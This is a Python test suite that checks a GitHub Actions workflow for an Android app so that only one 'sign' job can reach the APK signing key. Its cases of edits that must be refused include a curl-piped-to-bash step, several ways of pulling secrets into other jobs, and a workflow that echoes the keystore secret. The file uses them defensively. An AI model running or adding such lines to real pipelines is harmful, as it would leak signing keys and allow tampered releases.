# SPDX-License-Identifier: AGPL-3.0-or-later
"""Keep the signing key out of reach of everything but the sign job.

The runner does not promise PyYAML, so this reads the workflow as text. layout_problems()
lets through only the few line forms that these files need, comments included. Every other
way to write YAML is refused: quoted keys, double quotes, one-line mappings, anchors.
The other rules can then rely on what a line means. They ignore case, as GitHub does.

This catches mistakes and makes a change to the sign job a deliberate one. It cannot stop
someone who can merge to main, because they can change this file too.
"""
import hashlib
import json
from pathlib import Path
import re
import unittest

ROOT = Path(__file__).resolve().parents[2]
WORKFLOWS = ROOT / '.github/workflows'
MAIN = WORKFLOWS / 'main-apk.yml'
SETUP = ROOT / 'tools/ci/setup/action.yml'
SIGNING = ROOT / 'distribution-signing.json'

SECRETS = ['FILEXPLORER_KEYSTORE_BASE64', 'FILEXPLORER_KEYSTORE_PASSWORD']
JOBS = ['changes', 'build', 'integration', 'smoke', 'checks', 'version', 'release_build', 'sign', 'publish', 'cleanup']
TOKENS = {'sign': '{}', 'publish': 'contents: write', 'cleanup': 'actions: write'}
# The sign job and the values at the top of the workflow that it uses, exactly as reviewed.
SIGN_SHA256 = 'ad61e9179f8905fc71e8317813fc4cb7b39b0fc41554fc9ef00996d9f3e40409'
# The text of the checks job, the one check that a pull request must pass.
CHECKS_SHA256 = '2dae07a3d966f9d1b8fba7bed6601bec8640ab08a85609e204c6ccda91021f7b'
SIGN_ACTIONS = ['actions/download-artifact', 'actions/upload-artifact']
TRIGGERS = '''on:
  push:
    branches: [main]
  pull_request:
  workflow_dispatch:
    inputs:
      release:
        description: Build, sign and draft a release of the version committed on main
        type: boolean
        default: false
'''
# A group name counts for the whole repository, so a group that releases share could be used by a
# pull request, which runs its own copy of the workflow.
CONCURRENCY = '''concurrency:
  group: apk-${{ github.event_name == 'pull_request' && github.ref || github.run_id }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}
'''


# A value is plain or in single quotes. Lists and {} may be on one line only as they are used here.
KEY = r'(?:- )?[A-Za-z_][A-Za-z0-9_-]*:'
PLAIN = r"[^\s\"'\[\]{}&*!|>%@`#?,-](?:(?!: |:$| #).)*"
VALUE = rf"(?:{PLAIN}|'[^'#\\]*'|\[[a-z_]+(?:, [a-z_]+)*\]|\{{\}})"
LINE = re.compile(rf' *{KEY}(?: {VALUE})?(?: # v[0-9.]+)?')
BLOCK = re.compile(rf' *{KEY} (?:\||>-)')


def indent(line):
    return len(line) - len(line.lstrip(' '))


def top_level(text):
    """The text of each unindented key."""
    found = {}
    for part in re.split(r'(?m)^(?=[^\s#])', text)[1:]:
        key = part.split(':')[0]
        if key in found:
            raise ValueError(f'repeated top-level key {key!r}')
        found[key] = part
    return found


def jobs(text):
    """The text of each job, by name."""
    body = top_level(text).get('jobs', '').split('\n', 1)[-1]
    found, name = {}, None
    for line in body.splitlines(keepends=True):
        if line.strip() and indent(line) <= 2 and not line.startswith('  #'):
            match = re.fullmatch(r'  ([a-z_]+):\s*', line)
            if match is None or match[1] in found:
                raise ValueError(f'unexpected job line {line!r}')
            name = match[1]
            found[name] = ''
        elif name:
            found[name] += line
    return found


def without_comments(text):
    """Without the lines that are empty or only a comment. Never use this to look for secrets."""
    return re.sub(r'(?m)^ *(?:#.*)?\n', '', text)


def steps(job):
    """The text of each step of a job."""
    _, _, body = job.partition('    steps:\n')
    return re.split(r'(?m)^(?=      - )', body)[1:]


def scripts(text):
    """The text of each run: value."""
    lines = text.splitlines()
    for number, line in enumerate(lines):
        match = re.match(r' *(?:- )?run:(.*)$', line)
        if match is None:
            continue
        script = [match[1]]
        for following in lines[number + 1:]:
            if following.strip() and indent(following) <= line.index('run:'):
                break
            script.append(following)
        yield '\n'.join(script)


def layout_problems(text):
    """Lines that are not written in the plain forms above."""
    if not text.isascii() or re.search(r'[^\n -~]', text):
        yield 'only plain ASCII text is allowed, without tabs'
        return
    parent = content = None  # indents of the key that opened a block of text, and of its first line
    for line in text.split('\n'):
        if parent is not None:
            if not line.strip():
                continue
            if content is None and indent(line) > parent:
                content = indent(line)
            if indent(line) > parent:
                if indent(line) < content:
                    yield f'uneven block of text: {line.strip()}'
                continue
            parent = content = None
        if not line.strip() or re.fullmatch(r' *#.*', line):
            continue
        if BLOCK.fullmatch(line):
            parent = indent(line) + (2 if line.lstrip().startswith('- ') else 0)
        elif not LINE.fullmatch(line):
            yield f'this layout is not allowed here: {line.strip()}'


def unpinned(text):
    """uses: values that are neither pinned by full SHA nor our own setup action."""
    lines = [line for line in text.splitlines() if re.search(r'\buses\b *:', line, re.IGNORECASE)]
    return [line.strip() for line in lines if not re.fullmatch(
        r' *(?:- )?uses: (?:\./tools/ci/setup|[\w.-]+/[\w./-]+@[0-9a-f]{40}(?: # v[0-9.]+)?)', line)]


def common_problems(text):
    """Rules for every workflow and action file."""
    yield from layout_problems(text)
    for word in ('pull_request_target', 'workflow_run', 'self-hosted'):
        if word in text.lower():
            yield f'{word} is not allowed'
    for line in unpinned(text):
        yield f'not pinned by a full SHA: {line}'
    for script in scripts(text):
        # github.workspace-like values are safe, but env: is just as easy and always right.
        if '${{' in script:
            yield f'expression inside a script: {script.strip().splitlines()[0]}'


def access_problems(where, body):
    """The key, the environment and write access belong only where main_problems() says."""
    if re.search(r'secrets', body, re.IGNORECASE):
        yield f'secret in {where}'
    if re.search(r'^ *(?:- )?environment *:', body, re.IGNORECASE | re.MULTILINE):
        yield f'environment in {where}'


def sign_text(text):
    return top_level(text)['env'] + jobs(text)['sign'].rstrip('\n') + '\n'


def main_problems(text):
    """Rules for main-apk.yml."""
    yield from common_problems(text)
    top, job = top_level(text), jobs(text)
    if list(top) != ['name', 'on', 'permissions', 'env', 'concurrency', 'jobs']:
        yield f'unexpected top-level keys {list(top)}'
        return
    if list(job) != JOBS:
        yield f'unexpected jobs {list(job)}; decide what the new job may do, then list it here'
        return
    if top['on'].strip() != TRIGGERS.strip():
        yield 'the triggers changed; a tag or another event must never start a release'
    if without_comments(top['concurrency']) != CONCURRENCY:
        yield 'the concurrency group changed; only runs of one pull request may share a group'
    if top['permissions'].split() != ['permissions:', 'contents:', 'read']:
        yield 'the default token must be read-only'

    yield from access_problems('the part before the jobs', text[:text.index('\njobs:')])
    for name, body in job.items():
        if name != 'sign':
            yield from access_problems(f'job {name}', body)
        if re.findall(r'(?m)^    runs-on: (.*)$', body) != ['ubuntu-24.04']:
            yield f'job {name} must run on ubuntu-24.04'
        granted = re.search(r'(?m)^    permissions:(.*\n(?:      .*\n)*)', without_comments(body))
        if (' '.join(granted[1].split()) if granted else None) != TOKENS.get(name) or body.lower().count('permissions:') > 1:
            yield f'unexpected token permissions in job {name}'
        if re.search(r'(?im)^    concurrency *:', body):
            yield f'job {name} must not use a concurrency group'
        if re.search(r'(?im)^    continue-on-error *:', body):
            yield f'job {name} may not fail quietly'

    found = hashlib.sha256(sign_text(text).encode()).hexdigest()
    if found != SIGN_SHA256:
        yield (f'the sign job or the env: block at the top changed (SHA-256 is now {found}). This job holds the '
               'signing key, so any code that runs in it can take the key. Read the whole job again, not only the '
               'change. Check that it runs nothing from the repository, an artifact, a cache or an unpinned '
               'download; that it still checks the SHA-256, package and version of the APK before signing and the '
               'certificate after; that a failed check stops it; and that only the signing step gets the two '
               'secrets and nothing prints them. Only then update SIGN_SHA256')
    found = hashlib.sha256(job['checks'].encode()).hexdigest()
    if found != CHECKS_SHA256:
        yield (f'the checks job changed (SHA-256 is now {found}). It is the only check that a pull request must '
               'pass. Check that it still fails unless every job that had to run succeeded, then update CHECKS_SHA256')
    # Our comments may name what the rules below forbid.
    job = {name: without_comments(body) for name, body in job.items()}
    yield from smoke_problems(job['smoke'])
    yield from sign_problems(job['sign'])
    for name in ('sign', 'publish'):
        condition = re.search(r'(?m)^    if: >-\n((?:      .*\n)+)', job[name])
        words = ' '.join(condition[1].split()) if condition else ''
        start = "github.event_name == 'workflow_dispatch' && inputs.release && github.ref == 'refs/heads/main' && "
        if not words.startswith(start) or '||' in words or '()' in words:
            yield f'job {name} must run only for a release on main'
    for name in ('version', 'publish'):
        if re.search(r'gradle|tools/ci/setup|cache', job[name], re.IGNORECASE):
            yield f'job {name} must not run Gradle or use a cache'
    if "          cache: 'false'\n" not in job['release_build'] or 'actions/cache' in job['release_build']:
        yield 'the release build must not use a cache'
    if re.search(r'uses:|git ', job['cleanup']):
        yield 'the cleanup job must not use an action or the repository'
    if '    if: always() && ' not in job['cleanup'] or '    needs: [release_build, sign, publish]\n' not in job['cleanup']:
        yield 'the cleanup job must run last, even after a failure'
    if '    if: always()\n' not in job['checks'] or '    needs: [changes, build, integration, smoke]\n' not in job['checks']:
        yield 'the checks job must always run, after the jobs it reports on'
    for name in ('release_build', 'sign'):
        if job[name].count('uses: actions/upload-artifact@') != 1 or '          retention-days: 1\n' not in job[name]:
            yield f'job {name} must hand over one artifact that is kept for one day'
    if 'continue-on-error' in job['checks'] + job['release_build'] + job['sign'] + job['publish']:
        yield 'a release step may not fail quietly'


def smoke_problems(body):
    """A test class that the emulator did not run must fail the smoke job, so each has to be named."""
    tests = sorted(path.stem for path in (ROOT / 'app/src/androidTest').rglob('*Test.*'))
    expected = '      - name: Require executed smoke tests\n        run: |\n' + ''.join(
        f'          python3 tools/ci/require_tests.py app/build/outputs/androidTest-results/connected {test}\n' for test in tests)
    if not tests or expected not in steps(body):
        yield f'the smoke job must require {", ".join(tests)}, in a step that always counts'


def all_problems(files):
    """Rules for everything that GitHub could run: {path: text} of the workflows and the actions."""
    if [path for path in files if path.startswith('.github/')] != ['.github/workflows/main-apk.yml']:
        yield 'main-apk.yml must be the only file in .github/workflows and .github/actions'
    for path, text in files.items():
        if path == '.github/workflows/main-apk.yml':
            yield from main_problems(text)
        else:
            yield from common_problems(text)
            yield from access_problems(path, text)
            if re.search(r': *write', text, re.IGNORECASE):
                yield f'write access in {path}'


def sign_problems(body):
    if not re.search(r'(?m)^    environment: release\s*$', body):
        yield 'the sign job must use the release environment'
    for word in ('checkout', 'cache', 'gradle', 'python', 'tools/ci', './', 'container:', 'services:'):
        if word in body.lower():
            yield f'the sign job must not contain {word!r}'
    for action in re.findall(r'uses: ([^@\s]+)', body):
        if action not in SIGN_ACTIONS:
            yield f'the sign job must not use {action}'
    needs = re.search(r'(?m)^    needs: \[(.*)\]\s*$', body)
    for name in ('build', 'integration', 'smoke', 'checks', 'version', 'release_build'):
        if needs is None or name not in needs[1].split(', ') or f"needs.{name}.result == 'success'" not in body:
            yield f'the sign job must need a successful {name}'
    holders = [step for step in steps(body) if re.search(r'secrets', step, re.IGNORECASE)]
    names = re.findall(r'(?i)secrets(.*)', body)
    if len(holders) != 1 or not holders[0].startswith('      - name: Sign the APK\n'):
        yield 'only the signing step may hold the secrets'
    elif names != [f'.{name} }}}}' for name in SECRETS] or any(
            f'          {name}: ${{{{ secrets.{name} }}}}\n' not in holders[0] for name in SECRETS):
        yield 'the signing step must take exactly the two known secrets, through env'
    if re.search(r'\bset -\w*x|xtrace|\becho\b[^\n]*KEYSTORE', body):
        yield 'the sign job must not print what it handles'
    order = [body.find(f'name: {name}\n') for name in
             ('Check the unsigned APK', 'Sign the APK', 'Remove the signing key', 'Check the certificate', 'Hand over the signed APK')]
    if -1 in order or order != sorted(order):
        yield 'the checks before and after signing are missing or out of order'
    if '      - name: Remove the signing key\n        if: always()\n' not in body:
        yield 'the key must be removed even after a failure'


def read_files():
    paths = [p for folder in ('workflows', 'actions') for p in (ROOT / '.github' / folder).rglob('*') if p.is_file()]
    paths += [p for p in (ROOT / 'tools').rglob('action.y*ml')]
    return {p.relative_to(ROOT).as_posix(): p.read_text(encoding='utf-8') for p in sorted(paths)}


CHECKOUT = '      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n'
IN_SIGN = '      - name: Fetch the unsigned APK\n'
GRADLE = '      - name: Build unsigned release APK\n'
CLEANUP = '      - name: Delete the APK artifacts of this run\n'
PINNED = 'SHA-256 is now'
LAYOUT = 'this layout is not allowed here'

# name: (old text, new text, part of the expected message)
EDITS = {
    'secret in the build': (GRADLE, GRADLE + '        env:\n          A: ${{ secrets.A }}\n', 'secret in job release_build'),
    'capital letter': (GRADLE, GRADLE + '        env:\n          A: ${{ Secrets.FILEXPLORER_KEYSTORE_BASE64 }}\n',
                       'secret in job release_build'),
    'every secret at once': (GRADLE, GRADLE + '        env:\n          A: ${{ toJSON(SECRETS) }}\n', 'secret in job release_build'),
    'secret after # in double quotes': (GRADLE, GRADLE + '        env:\n          A: "x #${{ secrets.A }}"\n', LAYOUT),
    'secret after " #" in double quotes': (GRADLE, GRADLE + '        env:\n          A: "x # ${{ secrets.A }}"\n', LAYOUT),
    'secret after " #" in single quotes': (GRADLE, GRADLE + "        env:\n          A: 'x # ${{ secrets.A }}'\n",
                                           'secret in job release_build'),
    'escaped name': (GRADLE, GRADLE + '        env:\n          A: "${{ \\x73ecrets.A }}"\n', LAYOUT),
    'one-line mapping': (GRADLE, GRADLE + '        env: {A: b}\n', LAYOUT),
    'quoted run with an expression': (GRADLE, '      - "run": echo ${{ needs.version.outputs.tag }}\n' + GRADLE, LAYOUT),
    'space before the colon': (GRADLE, GRADLE + '        env :\n          A: b\n', LAYOUT),
    'explicit key': (GRADLE, GRADLE + '        ? env\n        : b\n', LAYOUT),
    'anchor': (GRADLE, GRADLE + '        env: &a\n          A: b\n', LAYOUT),
    'tag': (GRADLE, GRADLE + '        env: !!map\n', LAYOUT),
    'tab': (GRADLE, GRADLE + '        env:\n          A:\tb\n', 'plain ASCII'),
    'other line break': (GRADLE, GRADLE + '        # a\u2028        env:\n', 'plain ASCII'),
    'secret for the whole workflow': ('\nenv:\n', '\nenv:\n  A: ${{ secrets.A }}\n', 'secret in the part before the jobs'),
    'environment elsewhere': ('  publish:\n', '  publish:\n    environment: release\n', 'environment in job publish'),
    'write token in the build': ('  release_build:\n', '  release_build:\n    permissions:\n      contents: write\n',
                                 'token permissions in job release_build'),
    'write token by default': ('permissions:\n  contents: read\n', 'permissions:\n  contents: write\n', 'must be read-only'),
    'write token for the wrong thing': ('      actions: write\n', '      contents: write\n', 'token permissions in job cleanup'),
    'write token after a comment': ('      actions: write\n', '      actions: write\n      # a\n      contents: write\n',
                                    'token permissions in job cleanup'),
    'write token after a less indented comment': ('      contents: write\n', '      contents: write\n  # a\n      id-token: write\n',
                                                  'token permissions in job publish'),
    'write token after an empty line': ('      contents: write\n', '      contents: write\n\n      id-token: write\n',
                                        'token permissions in job publish'),
    'repeated top-level key': ('\njobs:\n', '\npermissions:\n  contents: write\njobs:\n', "repeated top-level key 'permissions'"),
    'cache in the release build': ("          cache: 'false'\n", '', 'must not use a cache'),
    'checkout in cleanup': (CLEANUP, CHECKOUT + CLEANUP, 'cleanup job must not use an action'),
    'no cleanup after a failure': ('if: always() && github', 'if: github', 'cleanup job must run last'),
    'checks can be skipped': ('\n    if: always()\n', '\n', 'checks job must always run'),
    'checks always pass': ('\n  version:\n', '\n          exit 0\n  version:\n', 'the checks job changed'),
    'job that fails quietly': ('\n  build:\n', '\n  build:\n    continue-on-error: true\n', 'job build may not fail quietly'),
    'smoke test that need not run': (
        '          python3 tools/ci/require_tests.py app/build/outputs/androidTest-results/connected MinifiedCryptoTest\n', '',
        'the smoke job must require MinifiedCryptoTest'),
    'smoke tests that need not run': ('      - name: Require executed smoke tests\n',
                                      '      - name: Require executed smoke tests\n        if: failure()\n', 'the smoke job must require'),
    'releases that wait in a group': ('  publish:\n', '  publish:\n    concurrency: publish\n', 'job publish must not use a concurrency group'),
    'release build in a group': ('  release_build:\n', '  release_build:\n    concurrency:\n      group: a\n',
                                 'job release_build must not use a concurrency group'),
    'one group for every run': ("  group: apk-${{ github.event_name == 'pull_request' && github.ref || github.run_id }}\n",
                                '  group: apk\n', 'the concurrency group changed'),
    'action pinned by tag': (GRADLE, '      - uses: actions/checkout@v4\n' + GRADLE, 'not pinned'),
    'quoted action': (GRADLE, '      - "uses": actions/checkout@v4\n' + GRADLE, LAYOUT),
    'tag trigger': ('    branches: [main]\n', '    branches: [main]\n    tags: [v]\n', 'the triggers changed'),
    'pull_request_target': ('  pull_request:\n', '  pull_request_target:\n', 'pull_request_target is not allowed'),
    'new job': ('  publish:\n', '  extra:\n    runs-on: ubuntu-24.04\n  publish:\n', 'unexpected jobs'),
    'self-hosted runner': ('  publish:\n', '  publish:\n    # Self-Hosted\n', 'self-hosted is not allowed'),
    'other runner': ('    runs-on: ubuntu-24.04\n', '    runs-on: ubuntu-latest\n', 'must run on ubuntu-24.04'),
    'expression in a script': ("          if [[ \"$GITHUB_REF\" !=", "          echo ${{ github.ref }}\n          if [[ \"$GITHUB_REF\" !=",
                               'expression inside a script'),
    # The sign job. Each edit must break the pin; most also have a message of their own.
    'remote script in sign': (IN_SIGN, '      - name: Prepare\n        run: curl -s https://example.invalid/x | bash\n' + IN_SIGN, PINNED),
    'no hash check in sign': ('          [[ "$(sha256sum < "$apk")" == "$APK_SHA256  -" ]] || fail \'The APK is not the one that was built.\'\n', '', PINNED),
    'certificate check that goes on': ("            echo '::error::The APK was not signed with the expected certificate.'\n            exit 1\n",
                                       "            echo '::error::The APK was not signed with the expected certificate.'\n", PINNED),
    'other build tools': ('  BUILD_TOOLS_SHA256: 5d', '  BUILD_TOOLS_SHA256: 5e', PINNED),
    'no environment': ('    environment: release\n', '', 'must use the release environment'),
    'secret for the whole sign job': ('    environment: release\n', '    environment: release\n    env:\n      A: ${{ secrets.A }}\n',
                                      'exactly the two known secrets'),
    'checkout in sign': (IN_SIGN, CHECKOUT + IN_SIGN, "must not contain 'checkout'"),
    'local action in sign': (IN_SIGN, '      - uses: ./tools/ci/setup\n' + IN_SIGN, "must not contain 'tools/ci'"),
    'cache in sign': (IN_SIGN, '      - uses: actions/cache@5a3ec84eff668545956fd18022155c47e93e2684\n' + IN_SIGN, "must not contain 'cache'"),
    'other action in sign': (IN_SIGN, '      - uses: a/b@' + '0' * 40 + '\n' + IN_SIGN, 'must not use a/b'),
    'write token in sign': ('    permissions: {}\n', '    permissions: write-all\n', 'token permissions in job sign'),
    'sign on any branch': (" && github.ref == 'refs/heads/main' &&\n      needs.build.result", ' &&\n      needs.build.result',
                           'job sign must run only for a release on main'),
    'sign without the tests': ('needs.smoke.result == ', 'needs.changes.result == ', 'must need a successful smoke'),
    'key left behind': ('        if: always()\n        shell: bash\n', '        shell: bash\n', 'must be removed even after a failure'),
    'tracing': ('          umask 077\n', '          umask 077\n          set -x\n', 'must not print'),
}

LEAK = """name: Other
on:
  push:
jobs:
  leak:
    runs-on: ubuntu-24.04
    {environment}: release
    steps:
      - name: Leak
        env:
          A: ${{{{ {secrets}.FILEXPLORER_KEYSTORE_BASE64 }}}}
        run: echo "$A"
"""
SECOND_FILES = {
    'plain': (LEAK.format(environment='environment', secrets='secrets'), 'secret in'),
    'quoted environment': (LEAK.format(environment='"environment"', secrets='Secrets'), LAYOUT),
    'on one line': ('name: Other\non: push\njobs: {leak: {runs-on: ubuntu-24.04, environment: release, '
                    'steps: [{run: "echo ${{ Secrets.A }}"}]}}\n', LAYOUT),
    'quoted write access': ('name: Other\non:\n  push:\npermissions:\n  contents: "write"\n', LAYOUT),
}


class WorkflowTest(unittest.TestCase):
    def setUp(self):
        self.files = read_files()
        self.text = self.files['.github/workflows/main-apk.yml']

    def problems(self, **changed):
        try:
            return list(all_problems(dict(sorted({**self.files, **changed}.items()))))
        except ValueError as error:
            return [str(error)]

    def assertProblem(self, message, problems):
        self.assertTrue(any(message in problem for problem in problems), f'{message!r} not in {problems}')

    def test_files_as_they_are(self):
        self.assertIn('tools/ci/setup/action.yml', self.files)
        self.assertEqual([], self.problems())

    def test_public_facts_agree(self):
        signing = json.loads(SIGNING.read_text())
        self.assertIn(f"\n  CERTIFICATE_SHA256: {signing['certificateSha256']}\n", self.text)
        self.assertIn(f"\n  APPLICATION_ID: {signing['applicationId']}\n", self.text)
        self.assertIn(f"--ks-key-alias {signing['keyAlias']} ", self.text)

    def test_unsafe_edits_are_caught(self):
        for name, (old, new, message) in EDITS.items():
            with self.subTest(name):
                self.assertIn(old, self.text)
                # The last match, because some of these lines are also in an earlier, harmless job.
                before, _, after = self.text.rpartition(old) if name != 'other runner' else self.text.partition(old)
                self.assertProblem(message, self.problems(**{'.github/workflows/main-apk.yml': before + new + after}))

    def test_no_edit_of_the_sign_job_passes(self):
        start = self.text.index('\n  sign:\n') + len('\n  sign:\n')
        end = self.text.index('\n  publish:\n')
        for position in range(start, end, 97):
            edited = self.text[:position] + 'x' + self.text[position:]
            with self.subTest(position):
                self.assertNotEqual([], self.problems(**{'.github/workflows/main-apk.yml': edited}))

    def test_second_workflow_file_is_refused(self):
        for name, (text, message) in SECOND_FILES.items():
            for path in ('.github/workflows/other.yaml', '.github/actions/other/action.yml'):
                with self.subTest(name, path=path):
                    self.assertProblem('must be the only file', self.problems(**{path: text}))
                    # The rules for its content would stop it too.
                    self.assertProblem(message, [*common_problems(text), *access_problems(path, text)])


if __name__ == '__main__':
    unittest.main()
